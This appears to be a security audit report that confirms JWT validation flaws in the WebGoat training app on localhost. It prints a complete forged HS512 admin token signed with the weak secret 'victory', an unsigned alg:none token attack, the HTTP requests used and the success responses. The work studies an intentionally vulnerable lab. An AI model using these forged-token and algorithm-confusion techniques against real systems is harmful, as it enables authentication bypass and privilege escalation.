# H8 Independent Audit — broken-auth (JWT lesson)

**Hypothesis:** JWT lesson endpoints validate tokens incompletely (weak/secret key, algorithm/claim misuse), allowing forged or algorithm-confused tokens to authenticate or elevate privileges.

**Target:** `http://localhost:8280/WebGoat`  
**Location:** `lessons/jwt` (`JWTVotesEndpoint`)  
**Auditor method:** independent reproduction (own payloads, no verifier evidence)

---

## Source review (independent)

`targets/webgoat/src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java`:

- Static signing material: `JWT_PASSWORD = TextCodec.BASE64.encode("victory")` — dictionary-strength secret, shared for all users.
- Lesson login (`GET /JWT/votings/login?user=Tom`) always issues `admin=false`.
- Admin action `POST /JWT/votings` (`resetVotes`) trusts the `admin` claim after:
  ```java
  Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
  boolean isAdmin = Boolean.valueOf(String.valueOf(claims.get("admin")));
  ```
- Uses older jjwt `.parse()` (not restricted to signed JWS), which accepts unsigned `alg:none` tokens when the payload is otherwise processable.

---

## Setup

1. Registered disposable user `audith813233` / `pass12ab` via `POST /WebGoat/register.mvc`.
2. `POST /WebGoat/login` → session `JSESSIONID=1406F3886F9FB6363854B9C9619256E9`.
3. Confirmed auth: `GET /WebGoat/start.mvc` shows username + Logout.

---

## Reproduction steps and results

### A) Baseline: legitimate token (`admin=false`)

```
GET /WebGoat/JWT/votings/login?user=Tom
→ Set-Cookie: access_token=<HS512 JWT>
```

Decoded payload (server-issued):

```json
{"iat":1786577233,"admin":"false","user":"Tom"}
```

```
POST /WebGoat/JWT/votings
Cookie: JSESSIONID=...; access_token=<legit>
```

**Response:** `lessonCompleted: false`, feedback `"Only an admin user can reset the votes"`.

### B) Forged HS512 with weak secret `victory`, `admin=true`

Signing key bytes: `b"victory"` (matches `TextCodec.BASE64.encode("victory")` after jjwt’s base64 decode of the configured key string).

Independently built JWT:

```
header:  {"alg":"HS512","typ":"JWT"}
payload: {"iat":1786577233,"admin":"true","user":"Tom"}
```

```
POST /WebGoat/JWT/votings
Cookie: JSESSIONID=1406F3886F9FB6363854B9C9619256E9; access_token=eyJhbGciOiJIUzUxMiIsInR5cCI6IkpXVCJ9.eyJpYXQiOjE3ODY1NzcyMzMsImFkbWluIjoidHJ1ZSIsInVzZXIiOiJUb20ifQ.LZ6mvuKlMuqAFYZmBLBoWv4WGgUaW0QBIXRT5piV74pi3QrbtALAc9IWwUY3JVLtgMTzpOQo-8FhTkJoktv85w
```

**Response:**

```json
{
  "lessonCompleted": true,
  "feedback": "Congratulations. You have successfully completed the assignment.",
  "assignment": "JWTVotesEndpoint",
  "attemptWasMade": true
}
```

Privilege elevation: forged token performed the admin-only vote reset.

### C) Negative control: same forge, `admin=false`

Same secret, payload `admin=false` → `lessonCompleted: false`, `"Only an admin user can reset the votes"`.  
Confirms elevation is driven by the forged `admin` claim, not merely a valid signature.

### D) Negative control: wrong secret

HS512 with key `wrongsecret` + `admin=true` → `"Not a valid JWT token"` / `SignatureException`.  
Confirms the weak static secret is what enables forging.

### E) Algorithm confusion: `alg: none`

Unsigned token:

```
header:  {"alg":"none","typ":"JWT"}
payload: {"iat":...,"admin":"true","user":"Tom"}
token:   <header>.<payload>.
```

```
POST /WebGoat/JWT/votings
Cookie: JSESSIONID=...; access_token=<alg-none token>
```

**Response:** `lessonCompleted: true` (same admin reset success).

Parser accepts unsigned tokens and still honors `admin=true`.

---

## Verdict

**audited-confirmed**

Independent live tests show incomplete JWT validation on `POST /JWT/votings`:

1. **Weak static secret** (`victory`) allows offline forge of HS512 tokens.
2. **Admin claim is attacker-controlled** and alone grants the reset privilege.
3. **`alg:none` is accepted** by `Jwts.parser()...parse()`, enabling elevation without any secret.

Normal login tokens cannot reset votes; forged/confused tokens with `admin=true` can.
